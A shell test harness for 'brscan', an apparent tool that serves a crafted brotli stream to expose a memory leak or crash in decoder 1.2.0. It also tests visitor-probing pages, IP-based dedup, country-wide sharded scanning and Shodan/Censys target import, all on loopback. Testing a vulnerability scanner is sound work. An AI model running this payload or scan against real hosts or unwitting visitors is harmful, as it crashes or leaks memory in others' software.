#!/bin/sh
# Test harness for brscan. Lives entirely on loopback: a generated payload, one
# local server per check family, and two builds of the binary - one against the
# bundled 1.2.0 decoder, one against the system 1.2.1. The verdict of the tool
# is the length of the decoded body, so the harness asserts exactly that:
# 1.2.0 crashes on the leak and says vulnerable, 1.2.1 rejects the block switch
# with code -17 and says patched.
#
# Everything is built and written under $TMP, nothing lands in the repo.
# Servers go up through `setsid --fork` (a plain background job would die with
# the shell that owns it) and are killed through their own process group.
#
#   sh tests/check.sh            # or: make check
set -u

REPO=$(cd "$(dirname "$0")/.." && pwd)
BROTLI_SRC=${BROTLI_SRC:-}
if [ -z "$BROTLI_SRC" ]; then
    for d in "$REPO/../brotli" /usr/src/brotli /opt/brotli; do
        if [ -f "$d/c/dec/decode.c" ]; then
            BROTLI_SRC=$d
            break
        fi
    done
fi
CC=${CC:-cc}
CFLAGS=${CFLAGS:--O2 -Wall}
TMP=${TMP:-/tmp/brscan-check.$$}

PORT_MATRIX=${PORT_MATRIX:-8401}
PORT_ROUTES=${PORT_ROUTES:-8402}
PORT_DEDUPE=${PORT_DEDUPE:-8403}
PORT_FD=${PORT_FD:-8404}
PORT_SCAN=${PORT_SCAN:-8405}

REF_MD5=8262ad7ecd5263782080afcf2e3b585b
REF_STAGE1=23068693
REF_TOTAL=23068820
VULNLEN=8391286

FAILS=0
SRV_PIDS=""

say()  { printf '%s\n' "$*"; }
pass() { printf 'PASS  %s\n' "$*"; }
fail() { printf 'FAIL  %s\n' "$*"; FAILS=$((FAILS + 1)); }

cleanup() {
    for p in $SRV_PIDS; do
        kill -TERM "-$p" 2>/dev/null
        kill -TERM "$p" 2>/dev/null
    done
    # give them a moment, then make sure
    for p in $SRV_PIDS; do
        i=0
        while [ $i -lt 20 ] && kill -0 "$p" 2>/dev/null; do
            sleep 0.05
            i=$((i + 1))
        done
        kill -KILL "-$p" 2>/dev/null
        kill -KILL "$p" 2>/dev/null
    done
    rm -rf "$TMP"
}
trap cleanup EXIT
trap 'fail "interrupted by signal"; exit 130' INT TERM

# ---------------------------------------------------------------- utilities

# the pid of a server, matched on its own command line and on comm so that the
# shell running pgrep does not count: find_pid <pattern> <comm>
find_pid() {
    i=0
    while [ $i -lt 40 ]; do
        for p in $(pgrep -f "$1" 2>/dev/null); do
            if [ "$(cat "/proc/$p/comm" 2>/dev/null)" = "$(basename "$2")" ]; then
                printf '%s\n' "$p"
                return 0
            fi
        done
        sleep 0.1
        i=$((i + 1))
    done
    return 1
}

# listener pid straight from the kernel, so a server that came up in a way
# find_pid missed still ends up in the trap
pid_on_port() {
    ss -Hlptn "sport = :$1" 2>/dev/null | sed -n 's/.*pid=\([0-9]*\).*/\1/p' | head -n 1
}

port_busy() {
    curl -s -m 1 -o /dev/null "http://127.0.0.1:$1/stats" 2>/dev/null
}

# a server that is already on the port would silently share it (SO_REUSEPORT)
need_port() {
    if port_busy "$1"; then
        fail "port $1 is in use by another server, free it first"
        return 1
    fi
    return 0
}

# start_server <bin> <port> <payload> <workers>; prints nothing, records the pid
start_server() {
    sb_bin=$1; sb_port=$2; sb_pay=$3; sb_wrk=$4
    setsid --fork "$sb_bin" serve "$sb_pay" "$sb_port" "$sb_wrk" \
        >"$TMP/srv-$sb_port.log" 2>&1 </dev/null
    if ! sb_pid=$(find_pid "serve $sb_pay $sb_port" "$sb_bin"); then
        sb_pid=$(pid_on_port "$sb_port")
        if [ -n "$sb_pid" ]; then SRV_PIDS="$SRV_PIDS $sb_pid"; fi
        fail "could not find pid for server $sb_bin on port $sb_port: $(cat "$TMP/srv-$sb_port.log" 2>/dev/null)"
        return 1
    fi
    SRV_PIDS="$SRV_PIDS $sb_pid"
    i=0
    while [ $i -lt 50 ]; do
        if port_busy "$sb_port"; then return 0; fi
        if ! kill -0 "$sb_pid" 2>/dev/null; then
            fail "server on port $sb_port died at startup: $(cat "$TMP/srv-$sb_port.log" 2>/dev/null)"
            return 1
        fi
        sleep 0.1
        i=$((i + 1))
    done
    fail "server on port $sb_port not responding"
    return 1
}

stop_server() {
    sp_pid=$1
    [ -n "$sp_pid" ] || return 0
    kill -TERM "-$sp_pid" 2>/dev/null
    kill -TERM "$sp_pid" 2>/dev/null
    i=0
    while [ $i -lt 40 ] && kill -0 "$sp_pid" 2>/dev/null; do
        sleep 0.05
        i=$((i + 1))
    done
    kill -KILL "-$sp_pid" 2>/dev/null
    kill -KILL "$sp_pid" 2>/dev/null
}

# version of the decoder a build talks to, as major.minor.patch
lib_version() {
    cat >"$TMP/ver.c" <<'EOF'
#include <stdio.h>
#include <brotli/decode.h>
int main(void) {
    unsigned v = BrotliDecoderVersion();
    printf("%u.%u.%u\n", (v >> 24) & 0xffu, (v >> 12) & 0xffu, v & 0xffu);
    return 0;
}
EOF
    lv_out=$("$CC" -O2 -o "$TMP/ver" "$TMP/ver.c" "$@" 2>"$TMP/ver.err" \
        && "$TMP/ver") || { cat "$TMP/ver.err"; return 1; }
    printf '%s\n' "$lv_out"
}

first_line() {
    printf '%s\n' "$1" | head -n 1
}

# ---------------------------------------------------------------- build

build_all() {
    say "build"
    if [ ! -d "$BROTLI_SRC/c/dec" ]; then
        fail "no 1.2.0 sources in $BROTLI_SRC (set BROTLI_SRC)"
        return 1
    fi
    if [ ! -d "$BROTLI_SRC/c/common" ]; then
        fail "missing $BROTLI_SRC/c/common"
        return 1
    fi

    obj=$TMP/obj
    lib=$TMP/lib
    mkdir -p "$obj" "$lib" || return 1

    # 1.2.0 as static archives, so the vulnerable build cannot fall through to
    # the system 1.2.1 at run time
    for f in "$BROTLI_SRC"/c/common/*.c "$BROTLI_SRC"/c/dec/*.c; do
        o="$obj/$(basename "$f" .c).o"
        "$CC" -O2 -fPIC -I"$BROTLI_SRC/c/include" -c "$f" -o "$o" \
            >>"$TMP/build.log" 2>&1 || { fail "failed to compile $f"; cat "$TMP/build.log"; return 1; }
    done
    # -lbrotlidec plus -lbrotlicommon, as the two libraries they are
    dec_objs=""; com_objs=""
    for o in "$obj"/*.o; do
        case $(basename "$o") in
            decode.o|huffman.o|state.o|bit_reader.o|prefix.o|static_init.o)
                dec_objs="$dec_objs $o" ;;
            *) com_objs="$com_objs $o" ;;
        esac
    done
    # shellcheck disable=SC2086
    ar rcs "$lib/libbrotlidec.a" $dec_objs || { fail "failed to build libbrotlidec.a"; return 1; }
    # shellcheck disable=SC2086
    ar rcs "$lib/libbrotlicommon.a" $com_objs || { fail "failed to build libbrotlicommon.a"; return 1; }

    vuln_ver=$(lib_version -L"$lib" -lbrotlidec -lbrotlicommon)
    sys_ver=$(lib_version -lbrotlidec -lbrotlicommon)
    if [ "$vuln_ver" != "1.2.0" ]; then
        fail "local build is not 1.2.0, got $vuln_ver"
        return 1
    fi
    if [ "$sys_ver" != "1.2.1" ]; then
        fail "system library is not 1.2.1, got $sys_ver"
        return 1
    fi
    pass "1.2.0 from $BROTLI_SRC and system 1.2.1 found"

    BIN_VULN=$TMP/brscan-vuln
    BIN_SYS=$TMP/brscan-sys

    # headers come from the system (1.2.0 has no BROTLI_DECODER_ERROR_FORMAT_
    # BLOCK_SWITCH), the implementation from the archive
    "$CC" $CFLAGS -o "$BIN_VULN" "$REPO/brscan.c" "$REPO/scan.c" \
        -L"$lib" -lbrotlidec -lbrotlicommon -lpthread >>"$TMP/build.log" 2>&1
    if [ ! -x "$BIN_VULN" ]; then
        fail "vulnerable binary failed to build"
        cat "$TMP/build.log"
        return 1
    fi
    if ldd "$BIN_VULN" 2>/dev/null | grep -q 'libbrotli'; then
        fail "vulnerable binary picked up system libbrotli instead of 1.2.0"
        return 1
    fi

    "$CC" $CFLAGS -o "$BIN_SYS" "$REPO/brscan.c" "$REPO/scan.c" -lbrotlidec -lbrotlicommon -lpthread \
        >>"$TMP/build.log" 2>&1
    if [ ! -x "$BIN_SYS" ]; then
        fail "patched binary failed to build"
        cat "$TMP/build.log"
        return 1
    fi
    pass "both binaries built in $TMP (not committed to repo)"
}

# ---------------------------------------------------------------- payload

make_payload() {
    if ! "$BIN_VULN" gen "$TMP/p.bin" >"$TMP/gen1.log" 2>&1; then
        fail "gen failed"
        cat "$TMP/gen1.log"
        return 1
    fi
    if ! "$BIN_VULN" gen "$TMP/p2.bin" >"$TMP/gen2.log" 2>&1; then
        fail "second gen failed"
        cat "$TMP/gen2.log"
        return 1
    fi
    return 0
}

test_payload_identity() {
    say "payload: byte-for-byte reproducibility"
    if ! make_payload; then return 1; fi

    sz=$(wc -c <"$TMP/p.bin")
    if [ "$sz" -ne "$REF_TOTAL" ]; then
        fail "stream length $sz, expected $REF_TOTAL"
        return 1
    fi
    pass "stream length $REF_TOTAL"

    head -c "$REF_STAGE1" "$TMP/p.bin" >"$TMP/stage1.bin"
    s1sz=$(wc -c <"$TMP/stage1.bin")
    if [ "$s1sz" -ne "$REF_STAGE1" ]; then
        fail "stage1 truncated to $s1sz, expected $REF_STAGE1"
        return 1
    fi
    m1=$(md5sum <"$TMP/stage1.bin" | cut -d' ' -f1)
    if [ "$m1" != "$REF_MD5" ]; then
        fail "stage1+zeros md5 $m1, reference $REF_MD5"
        return 1
    fi
    pass "stage1 ($REF_STAGE1 bytes) matches reference md5"

    m2=$(md5sum <"$TMP/p2.bin" | cut -d' ' -f1)
    mfull=$(md5sum <"$TMP/p.bin" | cut -d' ' -f1)
    if [ "$m2" != "$mfull" ]; then
        fail "two gen runs produced different output: $mfull vs $m2"
        return 1
    fi
    pass "repeated gen is byte-for-byte identical"
    say "      (full stream md5 $mfull, $sz bytes)"

    d=$(python3 -c 'import sys; print(int.from_bytes(open(sys.argv[1],"rb").read()[-127:][11:15],"little"))' "$TMP/p.bin")
    if [ "$d" -eq 10495 ]; then
        pass "default variant is leak (0x28ff)"
    else
        fail "default landing offset $d, expected 10495"
    fi
    for v in crash leak; do
        "$BIN_SYS" gen --variant "$v" "$TMP/p-$v.bin" >/dev/null 2>&1 || {
            fail "gen --variant $v failed"
            return 1
        }
        d=$(python3 -c 'import sys; print(int.from_bytes(open(sys.argv[1],"rb").read()[-127:][11:15],"little"))' "$TMP/p-$v.bin")
        want=10495
        [ "$v" = crash ] && want=10240
        if [ "$d" -eq "$want" ]; then
            pass "variant $v: landing offset 0x$(printf '%x' "$d")"
        else
            fail "variant $v: landing offset $d, expected $want"
        fi
    done
    return 0
}

# ---------------------------------------------------------------- probe matrix

test_probe_matrix() {
    say "probe matrix on port $PORT_MATRIX"
    need_port "$PORT_MATRIX" || return 1
    if ! start_server "$BIN_VULN" "$PORT_MATRIX" "$TMP/p.bin" 2; then return 1; fi

    url="http://127.0.0.1:$PORT_MATRIX/oob?force=1"

    # vulnerable: 1.2.0 walks off the ring buffer, the handler reports the leak
    out=$("$BIN_VULN" probe "$url" 2>&1)
    rc=$?
    line=$(first_line "$out")
    if [ "$rc" -ne 0 ]; then
        fail "vulnerable binary exited with code $rc, expected 0: $line"
    elif ! printf '%s' "$line" | grep -Eq '^decoded 5[0-9][0-9][0-9] bytes, then the decoder (crashed|died on a signal)'; then
        fail "vulnerable binary: expected decoded 5xxx crash, got $line"
    elif ! printf '%s\n' "$out" | grep -q '=> vulnerable'; then
        fail "vulnerable binary did not say vulnerable: $line"
    else
        pass "1.2.0: $line => vulnerable, exit 0"
    fi

    # patched: 1.2.1 stops at 5098 and rejects the switch with -17, the code
    # itself is negative and not always printed
    out=$("$BIN_SYS" probe "$url" 2>&1)
    rc=$?
    line=$(first_line "$out")
    if [ "$rc" -ne 1 ]; then
        fail "patched binary exited with code $rc, expected 1: $line"
    elif ! printf '%s' "$line" | grep -Eq '^decoded 5098(, brotli code -17( \(_ERROR_FORMAT_BLOCK_SWITCH\))?)?$'; then
        fail "patched binary: expected decoded 5098, got $line"
    elif ! printf '%s\n' "$out" | grep -q '=> patched'; then
        fail "patched binary did not say patched: $line"
    else
        pass "1.2.1: $line => patched, exit 1"
    fi

    stop_server "${SRV_PIDS##* }"
    SRV_PIDS=$(printf '%s' "$SRV_PIDS" | sed 's/ [0-9]*$//')
}

# ---------------------------------------------------------------- routes

stat_field() {
    curl -s -m 5 "http://127.0.0.1:$PORT_ROUTES$1" 2>/dev/null |
        sed -n "s/.*\"$2\":\([0-9]*\).*/\1/p"
}

test_routes() {
    say "routes on port $PORT_ROUTES"
    need_port "$PORT_ROUTES" || return 1
    # one worker, so a counter bump and the /stats read land in the same process
    if ! start_server "$BIN_SYS" "$PORT_ROUTES" "$TMP/p.bin" 1; then return 1; fi
    base="http://127.0.0.1:$PORT_ROUTES"

    code=$(curl -s -m 5 -o "$TMP/root.html" -w '%{http_code}' "$base/")
    if [ "$code" != 200 ]; then
        fail "/ returned $code, expected 200"
    elif ! grep -q vulnerable "$TMP/root.html"; then
        fail "/ does not contain vulnerable in JS"
    else
        pass "/ 200 and vulnerable in JS"
    fi

    code=$(curl -s -m 5 -o "$TMP/stats.json" -w '%{http_code}' "$base/stats")
    if [ "$code" != 200 ]; then
        fail "/stats returned $code, expected 200"
    elif ! grep -Eq '"probes":[0-9]*,"(vuln|match)":[0-9]*' "$TMP/stats.json"; then
        fail "/stats is not json with counters: $(cat "$TMP/stats.json")"
    else
        pass "/stats 200 and json: $(cat "$TMP/stats.json")"
    fi

    before=$(stat_field /stats match)
    before_other=$(stat_field /stats other)
    code=$(curl -s -m 5 -o /dev/null -w '%{http_code}' "$base/report?len=$VULNLEN")
    if [ "$code" != 204 ]; then
        fail "/report?len=$VULNLEN returned $code, expected 204"
    else
        after=$(stat_field /stats match)
        after_other=$(stat_field /stats other)
        if [ "${after:-0}" -gt "${before:-0}" ]; then
            pass "/report?len=$VULNLEN counted in match ($before -> $after)"
        else
            fail "/report?len=$VULNLEN did not increase match counter ($before -> ${after:-?})"
        fi
        if [ "${after_other:-0}" -gt "${before_other:-0}" ]; then
            fail "/report?len=$VULNLEN went to other, not to match"
        fi
    fi

    code=$(curl -s -m 5 -o /dev/null -w '%{http_code}' "$base/oobx")
    if [ "$code" = 404 ]; then pass "/oobx 404"; else fail "/oobx returned $code, expected 404"; fi

    code=$(curl -s -m 5 -X POST -o /dev/null -w '%{http_code}' "$base/stats")
    if [ "$code" = 405 ]; then pass "POST /stats 405"; else fail "POST /stats returned $code, expected 405"; fi

    # whole probe body on the wire, chunk framing stripped: identical to the file
    code=$(curl -s -m 30 -o "$TMP/wire.bin" -w '%{http_code}' "$base/oob?force=1")
    wl=$(wc -c <"$TMP/wire.bin")
    if [ "$code" != 200 ]; then
        fail "/oob?force=1 returned $code, expected 200"
    elif [ "$wl" -ne "$REF_TOTAL" ]; then
        fail "/oob?force=1 returned $wl bytes, expected $REF_TOTAL"
    elif ! cmp -s "$TMP/wire.bin" "$TMP/p.bin"; then
        fail "/oob?force=1 returned the wrong stream"
    else
        pass "/oob?force=1 returned exactly $REF_TOTAL bytes, byte-for-byte identical"
    fi

    # keep-alive: two probes back to back on one connection, both complete
    rm -f "$TMP/ka1" "$TMP/ka2"
    curl -sv -m 60 "$base/oob?force=1" "$base/oob?force=1" \
        -o "$TMP/ka1" -o "$TMP/ka2" 2>"$TMP/ka.err"
    k1=$(wc -c <"$TMP/ka1" 2>/dev/null || echo 0)
    k2=$(wc -c <"$TMP/ka2" 2>/dev/null || echo 0)
    if [ "$k1" -ne "$REF_TOTAL" ] || [ "$k2" -ne "$REF_TOTAL" ]; then
        fail "keep-alive: bodies $k1 and $k2 bytes, expected $REF_TOTAL each"
    elif ! grep -qi 're-us\|reus' "$TMP/ka.err"; then
        fail "keep-alive: curl did not reuse the connection"
    else
        pass "keep-alive: two probes in a row in one connection, $REF_TOTAL bytes each"
    fi

    stop_server "${SRV_PIDS##* }"
    SRV_PIDS=$(printf '%s' "$SRV_PIDS" | sed 's/ [0-9]*$//')
}

# ---------------------------------------------------------------- dedupe

test_dedupe() {
    say "IP+UA dedup on port $PORT_DEDUPE"
    need_port "$PORT_DEDUPE" || return 1
    if ! start_server "$BIN_SYS" "$PORT_DEDUPE" "$TMP/p.bin" 1; then return 1; fi
    url="http://127.0.0.1:$PORT_DEDUPE/oob"

    code=$(curl -s -m 30 -A 'brscan-check' -o /dev/null -w '%{http_code}' "$url")
    if [ "$code" != 200 ]; then
        fail "first probe without force returned $code, expected 200"
    else
        pass "first probe without force 200"
    fi

    code=$(curl -s -m 30 -A 'brscan-check' -o /dev/null -w '%{http_code}' "$url")
    if [ "$code" = 204 ]; then
        pass "repeat with same UA 204"
    else
        fail "repeat with same UA returned $code, expected 204"
    fi

    code=$(curl -s -m 30 -A 'brscan-other' -o /dev/null -w '%{http_code}' "$url")
    if [ "$code" = 200 ]; then
        pass "different UA again 200"
    else
        fail "different UA returned $code, expected 200"
    fi

    code=$(curl -s -m 30 -A 'brscan-check' -o /dev/null -w '%{http_code}' "$url?force=1")
    if [ "$code" = 200 ]; then
        pass "force=1 bypasses dedup"
    else
        fail "force=1 returned $code, expected 200"
    fi

    stop_server "${SRV_PIDS##* }"
    SRV_PIDS=$(printf '%s' "$SRV_PIDS" | sed 's/ [0-9]*$//')
}

# ---------------------------------------------------------------- fd leak

count_fds() {
    ls "/proc/$1/fd" 2>/dev/null | wc -l
}

test_fd_leak() {
    say "fd leak on port $PORT_FD (200 probes)"
    need_port "$PORT_FD" || return 1
    if ! start_server "$BIN_SYS" "$PORT_FD" "$TMP/p.bin" 2; then return 1; fi
    pid=${SRV_PIDS##* }
    url="http://127.0.0.1:$PORT_FD/oob?force=1"

    # warm up so one-shot allocations and the payload fd are already counted
    "$BIN_SYS" probe "$url" >/dev/null 2>&1
    sleep 0.5
    before=$(count_fds "$pid")
    if [ "${before:-0}" -lt 1 ]; then
        fail "cannot read /proc/$pid/fd"
        return 1
    fi

    i=0
    bad=0
    while [ $i -lt 200 ]; do
        # 0 - vulnerable, 1 - patched, both are delivered probes
        "$BIN_SYS" probe "$url" >/dev/null 2>&1
        r=$?
        [ "$r" -eq 0 ] || [ "$r" -eq 1 ] || bad=$((bad + 1))
        i=$((i + 1))
    done
    if [ "$bad" -ne 0 ]; then
        fail "$bad of 200 probes failed"
    fi

    # let the closed connections settle, then compare
    after=$before
    i=0
    while [ $i -lt 100 ]; do
        after=$(count_fds "$pid")
        [ "${after:-0}" -le "$before" ] && break
        sleep 0.05
        i=$((i + 1))
    done
    if [ "${after:-9999}" -le "$before" ]; then
        pass "fd count did not grow: $before -> $after"
    else
        fail "fd count grew from $before to $after over 200 probes"
    fi

    if kill -0 "$pid" 2>/dev/null; then
        pass "server alive after 200 probes"
    else
        fail "server died after 200 probes"
    fi

    stop_server "$pid"
    SRV_PIDS=$(printf '%s' "$SRV_PIDS" | sed 's/ [0-9]*$//')
}

# ---------------------------------------------------------------- scan

test_scan() {
    say "scan modes"
    port=${PORT_SCAN:-8405}
    need_port "$port" || return 1
    start_server "$BIN_SYS" "$port" "$TMP/p.bin" 2 || return 1

    out=$("$BIN_SYS" scan --mode clients 2>&1)
    case $out in
        *"cannot be discovered"*"Run probe"*)
            pass "clients mode prints a link and steps" ;;
        *) fail "clients mode did not print a link: $out" ;;
    esac
    out=$("$BIN_SYS" scan --mode services 2>&1)
    case $out in
        *"cannot be judged"*"MchinaMd57764"*)
            pass "services mode explains the limit and links a PoC" ;;
        *) fail "services mode did not explain the limit: $out" ;;
    esac

    curl -s -m 10 -o /dev/null "http://127.0.0.1:$port/oob?force=1&hold=7&tail=13"
    if grep -q 'PROBE hold=7 tail=13' "$TMP/srv-$port.log"; then
        pass "probe: hold and tail query parameters reach the server"
    else
        fail "probe: hold and tail were not logged: $(tail -5 "$TMP/srv-$port.log")"
    fi
    curl -s -m 10 -o /dev/null \
        "http://127.0.0.1:$port/report?len=8391286&v=hold%3D7%26tail%3D13"
    if grep -q 'VERDICT len=8391286 .* v="hold%3D7%26tail%3D13"' "$TMP/srv-$port.log"; then
        pass "report: variant is logged with the verdict"
    else
        fail "report: variant was not logged: $(tail -5 "$TMP/srv-$port.log")"
    fi
    page=$(curl -s -m 10 "http://127.0.0.1:$port/")
    case $page in
        *"full=1"*"12000000"*) pass "page: full-stream mode is present" ;;
        *) fail "page: full-stream mode missing" ;;
    esac

    zdir=$TMP/zones
    mkdir -p "$zdir" || return 1
    printf '127.0.0.0/30:%s\n' "$port" >"$zdir/zz.zone"
    base="$BIN_SYS scan --country ZZ --zone-dir $zdir --authorized --include-private -c 4"

    out=$($base 2>&1)
    n=$(printf '%s\n' "$out" | grep -c ' patched ')
    if [ "$n" -eq 4 ] && printf '%s\n' "$out" | grep -q '4 targets, 0 vuln, 4 patched'; then
        pass "country zone: four loopback targets, four patched verdicts"
    else
        fail "country zone verdicts: $out"
    fi

    s1=$($base --shard 1/2 --seed 7 2>&1 | grep ' patched ' | awk '{print $1}' | sort)
    s2=$($base --shard 2/2 --seed 7 2>&1 | grep ' patched ' | awk '{print $1}' | sort)
    both=$(printf '%s\n%s\n' "$s1" "$s2" | sort)
    if [ "$(printf '%s\n' "$both" | grep -c .)" -eq 4 ] &&
       [ "$(printf '%s\n' "$both" | sort -u | grep -c .)" -eq 4 ]; then
        pass "shards are disjoint and cover the zone"
    else
        fail "shard coverage: $both"
    fi

    out=$($base -o "$TMP/scan.jsonl" 2>&1 >/dev/null)
    out=$($base -o "$TMP/scan.jsonl" --resume 2>&1)
    if printf '%s\n' "$out" | grep -q 'resume: 4 targets skipped'; then
        pass "resume skips every target already in jsonl"
    else
        fail "resume did not skip: $out"
    fi

    printf 'http://127.0.0.1:%s/oob?force=1\n::1\n' "$port" >"$TMP/urls.txt"
    out=$("$BIN_SYS" scan "$TMP/urls.txt" --port "$port" -c 2 2>&1)
    if [ "$(printf '%s\n' "$out" | grep -c ' patched ')" -eq 2 ]; then
        pass "scan: URL and IPv6 targets survive source normalization"
    else
        fail "scan: URL/IPv6 targets failed: $out"
    fi

    out=$("$BIN_SYS" probe --full "http://127.0.0.1:$port/oob?force=1" 2>&1)
    case $out in
        *patched*) pass "probe: --full still reports a patched decoder" ;;
        *) fail "probe --full: $out" ;;
    esac
    printf 'http://127.0.0.1:%s/oob?force=1\n' "$port" >"$TMP/one-url.txt"
    "$BIN_SYS" scan "$TMP/one-url.txt" --full -o "$TMP/full.jsonl" \
        >/dev/null 2>&1
    if grep -q '"full":1' "$TMP/full.jsonl"; then
        pass "scan: --full is recorded in jsonl"
    else
        fail "scan: --full missing from jsonl: $(cat "$TMP/full.jsonl")"
    fi

    stop_server "$(pid_on_port "$port")"
    SRV_PIDS=$(printf '%s' "$SRV_PIDS" | sed 's/ [0-9]*$//')
}

# ------------------------------------------------------------- server log

test_jsonlog() {
    say "serve json log"
    port=${PORT_JSON:-8406}
    need_port "$port" || return 1
    setsid --fork "$BIN_SYS" serve "$TMP/p.bin" "$port" 1 \
        --json-log "$TMP/serve.jsonl" >"$TMP/srv-$port.log" 2>&1 </dev/null
    jpid=$(pid_on_port "$port")
    if [ -z "$jpid" ]; then
        fail "server with json log did not start: $(cat "$TMP/srv-$port.log")"
        return 1
    fi
    SRV_PIDS="$SRV_PIDS $jpid"
    i=0
    while [ $i -lt 50 ] && ! port_busy "$port"; do
        sleep 0.1
        i=$((i + 1))
    done

    curl -s -m 10 -o /dev/null "http://127.0.0.1:$port/oob?force=1&hold=7&tail=13"
    curl -s -m 10 -o /dev/null \
        "http://127.0.0.1:$port/report?len=8391286&t=12&err=0&v=full%3D1"

    if grep -q '"event":"probe".*"variant":"leak","hold":7,"tail":13' "$TMP/serve.jsonl" &&
       grep -q '"event":"verdict".*"variant":"leak","len":8391286' "$TMP/serve.jsonl"; then
        pass "serve: probe and verdict written as JSON lines with variant"
    else
        fail "serve: json log incomplete: $(cat "$TMP/serve.jsonl" 2>/dev/null)"
    fi

    out=$("$BIN_SYS" report "$TMP/serve.jsonl")
    case $out in
        *"probes 1, verdicts 1"*"vulnerable 1, other 0, errors 0"*"leak"*"1 vuln, 0 other"*)
            pass "report: summarizes probes, verdicts and variants" ;;
        *) fail "report: unexpected summary: $out" ;;
    esac

    stop_server "$jpid"
    SRV_PIDS=$(printf '%s' "$SRV_PIDS" | sed 's/ [0-9]*$//')
}

# ------------------------------------------------------------- providers

test_candidates() {
    say "candidate adapters"
    cat >"$TMP/censys.json" <<'EOF'
{"result":{"hosts":[{"ip":"192.0.2.1","services":[{"port":80},{"port":443}]},
{"ip":"192.0.2.1","services":[{"port":80}]},{"ip":"2001:db8::1"}]}}
EOF
    cat >"$TMP/shodan.json" <<'EOF'
{"matches":[{"ip_str":"192.0.2.2","port":8080},
{"ip_str":"2001:db8::2","port":80},{"ip_str":"not-an-ip","port":80}]}
EOF
    python3 "$REPO/tools/candidates.py" censys "$TMP/censys.json" >"$TMP/censys.txt" 2>/dev/null
    python3 "$REPO/tools/candidates.py" shodan "$TMP/shodan.json" >"$TMP/shodan.txt" 2>/dev/null
    if [ "$(grep -c . "$TMP/censys.txt")" -eq 3 ] &&
       grep -q '^192.0.2.1:80$' "$TMP/censys.txt" &&
       grep -q '^192.0.2.1:443$' "$TMP/censys.txt" &&
       grep -q '^\[2001:db8::1\]:80$' "$TMP/censys.txt" &&
       [ "$(grep -c . "$TMP/shodan.txt")" -eq 2 ] &&
       grep -q '^192.0.2.2:8080$' "$TMP/shodan.txt" &&
       grep -q '^\[2001:db8::2\]:80$' "$TMP/shodan.txt"; then
        pass "candidates: Censys and Shodan exports, dedupe and IPv6"
    else
        fail "candidates: bad target list: $(cat "$TMP/censys.txt" "$TMP/shodan.txt")"
    fi

    out=$("$BIN_SYS" scan "$TMP/censys.txt" --dry-run 2>&1)
    case $out in
        *"dry-run: 3 targets"*"http://192.0.2.1:80/oob?force=1"*)
            pass "candidates: target list is accepted by scan" ;;
        *) fail "candidates: scan rejected the list: $out" ;;
    esac
}

# ---------------------------------------------------------------- run

mkdir -p "$TMP" || exit 1
say "brscan: checks (temp dir $TMP)"

build_all || exit 1
test_payload_identity || exit 1
test_probe_matrix
test_routes
test_dedupe
test_fd_leak
test_scan
test_jsonlog
test_candidates

say ""
if [ "$FAILS" -eq 0 ]; then
    say "all green"
    exit 0
fi
say "failures: $FAILS"
exit 1
